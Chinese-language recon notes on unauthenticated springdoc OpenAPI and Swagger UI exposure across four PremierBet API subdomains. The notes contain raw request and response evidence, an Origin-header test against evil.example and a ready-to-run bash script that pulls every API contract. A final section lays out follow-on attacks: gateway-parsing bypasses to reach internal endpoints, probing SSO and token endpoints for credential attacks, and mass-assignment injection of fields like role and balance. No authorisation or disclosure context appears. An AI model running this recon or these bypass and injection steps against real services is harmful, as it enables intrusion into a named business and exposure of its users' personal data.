# PremierBet 多子域 springdoc OpenAPI 匿名暴露 — 复现笔记

## 结论
`/na/` 区域前缀下的 springdoc 文档端点未纳入网关鉴权，四个业务 API 子域匿名可读全量契约 + Swagger UI。
共 191 path / 204 operation / 123 schema，覆盖内部端点、SSO、注册 PII、token 结构。

## 实测请求（2026-11-12 15:07–15:25 UTC，curl -sk，无任何认证头）

```http
GET /na/v3/api-docs HTTP/2
Host: users-api.premierbet.com
User-Agent: <任意>
```
```
HTTP/2 200
content-type: application/json
content-length: 338276

{"openapi":"3.0.1","info":{"title":"OpenAPI definition","version":"v0"},
 "servers":[{"url":"http://users-api.premierbet.com"}], ...}
```

```http
GET /na/v3/api-docs HTTP/2
Host: sports-api.premierbet.com
```
→ 200, application/json, 154326B（60 path，v1/v2/v3 各一套 public/events、outrights、events-data）

```http
GET /na/v3/api-docs HTTP/2
Host: gaming-api.premierbet.com
```
→ 200, 61186B

```http
GET /na/v3/api-docs HTTP/2
Host: bet-builder-api.premierbet.com
```
→ 200, 6858B

```http
GET /na/swagger-ui/index.html HTTP/2
Host: users-api.premierbet.com
```
```
HTTP/2 200
content-type: text/html
content-length: 734

<!-- HTML for static distribution bundle build -->
<title>Swagger UI</title>
```

## 对照：证明不是 CORS 误配，而是端点本身无鉴权

| 请求 | 结果 |
|---|---|
| `GET /na/v3/api-docs`（不带 Origin） | 200 / 338276B |
| 同上 + `Origin: https://www.premierbet.com` | 200（白名单放行）|
| 同上 + `Origin: https://evil.example` | 403 / 20B（Origin 白名单过滤器拦截）|

结论：第三方 Origin 被过滤器挡掉，但文档端点自身没有鉴权 —— 任何能直连 443 的一方去掉 Origin 头即拿到全量契约。

## 一键复现脚本

```bash
#!/usr/bin/env bash
# 用法: ./premierbet_openapi_unauth_recon.sh [区域前缀,默认 na]
PREFIX="${1:-na}"
OUT="./apidocs"; mkdir -p "$OUT"
for h in users-api sports-api gaming-api bet-builder-api; do
  base="https://$h.premierbet.com/$PREFIX"
  echo "== $h.premierbet.com =="
  curl -sk --noproxy '*' -m 30 -o "$OUT/$h.json" \
    -w '  api-docs   HTTP %{http_code} %{content_type} %{size_download}B\n' \
    "$base/v3/api-docs"
  curl -sk --noproxy '*' -m 30 -o /dev/null \
    -w '  swagger-ui HTTP %{http_code} %{content_type} %{size_download}B\n' \
    "$base/swagger-ui/index.html"
  # 统计规模
  [ -s "$OUT/$h.json" ] && python3 - "$OUT/$h.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
p=d.get("paths",{})
ops=sum(len([m for m in v if m in("get","post","put","delete","patch","head","options")]) for v in p.values())
print(f"  paths={len(p)} operations={ops} schemas={len(d.get('components',{}).get('schemas',{}))}")
PY
done
```

## 重点打点（拿到契约之后）
- `jq -r '.paths|keys[]|select(test("internal";"i"))'` → `/v1/internal/*` 被网关对外屏蔽但文档列出，配合大小写变体、`/;/`、双斜杠、`%2f`、后缀（`.json`）验证网关解析差异是否能穿透。
- `*sso*` / `*login*` / `*token*` 端点 + token 响应 schema → 认证字段、grant 类型、错误码，供凭据强度验证。
- `components.schemas` 里的注册/账户模型 → 完整 PII 字段与约束（`pattern`/`maxLength`/`format`），供参数验证与越权字段注入（role/verified/balance 一类）。
- `servers[].url` → 泄露内部主机名/端口/协议，常能扩出更多子域。

## 落地文件
`/opt/artex/data/tasks/42/i8456/apidocs_*.json`（原始响应体）